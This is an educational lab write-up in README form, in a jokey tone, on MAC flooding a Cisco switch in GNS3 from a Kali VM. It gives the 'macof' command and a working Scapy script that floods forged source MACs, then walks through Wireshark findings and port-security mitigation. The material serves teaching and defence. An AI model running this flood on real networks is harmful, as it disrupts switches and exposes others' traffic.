# MAC Flooding Lab

> A tiny, chaotic, and educational lab showing why unmanaged switches and silly attackers are a bad love story. It's like trying to date someone who keeps forgetting your name - eventually, things just fall apart.

## TL;DR (because we all love summaries)

* **Topology**: Cisco switch IOU L2 (`LAB-SW1`) connected to the internet and a Kali attacker VM (because every good story needs a villain)
* **Attack**: MAC flooding using `dsniff` (`macof`) and a small Scapy script that forges thousands of random source MAC addresses (like a printer that suddenly develops multiple personality disorder)
* **Effect**: The switch MAC address table filled with bogus entries → it started behaving like a hub (flooding), CPU lag, and lots of noise on Wireshark (basically network karaoke night)
* **Mitigation**: `switchport port-security` (sticky MACs, limit, violation shutdown/restrict) — we applied it and the attacker's interface was shut down. Victory dance included.

---

## Topology (GNS3)

![](./screenshots/1-topology.png)

## Why do this? (Besides wanting to watch the world burn)

This lab demonstrates *MAC flooding* — a classic layer-2 attack where the attacker overwhelms the switch's MAC address table with many bogus source MACs. When the table is full, the switch can't learn real MAC → it floods frames out of every port → confidentiality is lost (like being in a crowded room shouting your secrets and everyone's just nodding awkwardly). It's a great way to learn why port security and other switch features exist.

> **Important**: Do this only in a lab you own. Don't try this on real / production networks or other people's equipment. Seriously, network admins have enough reasons to drink coffee already.

---

## What I did (step-by-step)

### 1) Check connectivity on Kali and update

#### Verify we have Internet (because even hackers need cat videos)
![](./screenshots/2-connectivity.png)

#### Update + Upgrade (because yesterday's exploits are so last season)
![](./screenshots/3-update.png)

### Cleanup (because we're civilized chaos creators)
![](./screenshots/4-clean-apt.png)

**Observation**: ping succeeded, `apt` reported the system was already up-to-date. My disappointment was immeasurable and my day was ruined.

### 2) Prepare the switch

On the Cisco switch (console / telnet / vty):

![](./screenshots/5-switch-name.png)

Then check the MAC table:

![](./screenshots/6-show-mac-table.png)

Two dynamic MACs: one for the Internet uplink, one for the Kali VM. It's like a small, happy network family... for now.

### 3) Install `dsniff` and run `macof`

On Kali:

![](./screenshots/7-dsniff%20install.png)

#### find interface connected to the switch
![](./screenshots/8-interface.png)

#### run the MAC flooding tool (the digital equivalent of glitter bombing)

![](./screenshots/9-attack.png)
```bash
sudo macof -i eth0
```
![](./screenshots/10-attack-switch.png)

**Effect**: MAC flooding started. The switch MAC table grew rapidly with many bogus entries and the switch started to lag like a budget smartphone running Crysis.

### 4) Custom Scapy script (alternative to macof)

Create `macflood.py`:

```python
#!/usr/bin/env python3

from scapy.all import Ether, sendp
import random, time

iface = "eth0"
count = 10000

def random_mac():
    return "02:%02x:%02x:%02x:%02x:%02x" % tuple(random.randint(0,255) for _ in range(5))

for i in range(count):
    pkt = Ether(src=random_mac(), dst="ff:ff:ff:ff:ff:ff")/b"MACFLOOD"
    sendp(pkt, iface=iface, verbose=False)
    if i % 500 == 0:
        time.sleep(0.1)
```

![](./screenshots/12-clear-mac-table.png)

Run it:

![](./screenshots/13-perform-attack.png)

This sends 10k broadcast Ethernet frames each with a different random source MAC. It's like giving the switch amnesia, but with more packets.

### 5) Observe the switch

After starting the attack, `show mac address-table` shows *lots* of entries (many bogus MACs learned on the attacker port). The switch CPU showed load and responsiveness degraded (lag) - basically network puberty.

![](./screenshots/14-attack-result.png)

---

## What Wireshark shows (the digital soap opera)

![](./screenshots/15-wireshark.png)

When you capture on the attacker port or on the uplink, Wireshark will display:

* Lots of Ethernet frames with many different **source MAC** addresses (the forged ones) - it's like a MAC address identity crisis
* Many **destination MAC** addresses set to broadcast (`ff:ff:ff:ff:ff:ff`) if you used the script, or various MACs if tools craft different frames
* Sometimes you will also see varying **IP** source/destination values inside payloads (if the attacker tool builds frames with IP headers) — those are just fake payloads and may look like "lots of IPs". The switch doesn't care about IP when learning MACs; it only looks at the Ethernet header for the L2 table (because switches can't read IPs, they're Ethernet-illiterate)

**Why many different IPs and MACs?**

* The attacker forges numerous Ethernet frames with different source MAC addresses (and optionally random IP fields). The switch learns these many MACs on the same physical port. When the MAC table is saturated, for unknown destination MACs the switch floods traffic to all ports — which is what you see as a noisy capture on other links. It's basically network gossip spreading everywhere.

**Why do you see different source/dest IPs?**

* Either the flooding tool included pseudo IP payloads, or hosts on the network respond to broadcast/ARP traffic and produce additional IP traffic during the chaos. Also, because the switch starts flooding, frames intended for a single host reach everyone, causing a storm of replies from different IPs. It's like that one person who CC's everyone on emails.

## Mitigation (the good bit) — port security on the switch

We configured port-security on the attacker-facing interface and tested different behaviors. Because every party needs a bouncer.

Commands used:

![](./screenshots/16-secure-switch.png)

**Explanation:**

* `switchport mode access` — force the port to access mode (no trunking surprises, because surprises are for birthdays, not networks)
* `switchport port-security` — enable port security feature (the digital bouncer)
* `switchport port-security maximum 2` — limit the number of learned MACs on this port to 2 (because two's company, three's a crowd)
* `switchport port-security violation restrict` — when a violation occurs, the switch blocks the unknown MACs but keeps the port up; it increments SNMP counters and drops traffic from violating MACs (the polite bouncer)
* `switchport port-security mac-address sticky` — the switch dynamically learns MACs and stores them into running-config as secure MACs (nice for quick labs, like digital Post-it notes)

**Observation:**

* With `violation restrict`, alerts triggered and the switch still suffered some lag because the attacker continued to hammer the port (like that neighbor who won't stop playing Nickelback)
![](./screenshots/17-secure-switch-problem.png)
* Changing to `violation shutdown`:
![](./screenshots/18-secure-switch-shutdown.png)

caused the switch to *errdisable* and shut down the attacker interface — attacker lost connectivity to the LAN and the Internet (pings from attacker failed). It's the digital equivalent of "you can't sit with us."

**Result:** attacker disconnected. Sweet, sweet justice.

![](./screenshots/19-secure-switch.png)


## Extra defensive suggestions (beyond port-security)

* `bpduguard` on access ports — protects against some STP manipulations (because nobody likes topology surprises)
* `storm-control` — helps mitigate broadcast/unknown unicast storms (the network umbrella for rainy days)
* `dhcp snooping` + `dynamic arp inspection (DAI)` — prevents rogue DHCP/ARP tricks which sometimes accompany MAC attacks (the trust-but-verify approach)
* Use management plane policing and monitor CPU/memory, logging and SNMP traps for port-security violations (because paranoia is a virtue in networking)

**License / Safety**: For educational use only. Don't deploy attacks outside of lab environments you control. We are not responsible for any switches that develop trust issues after this lab.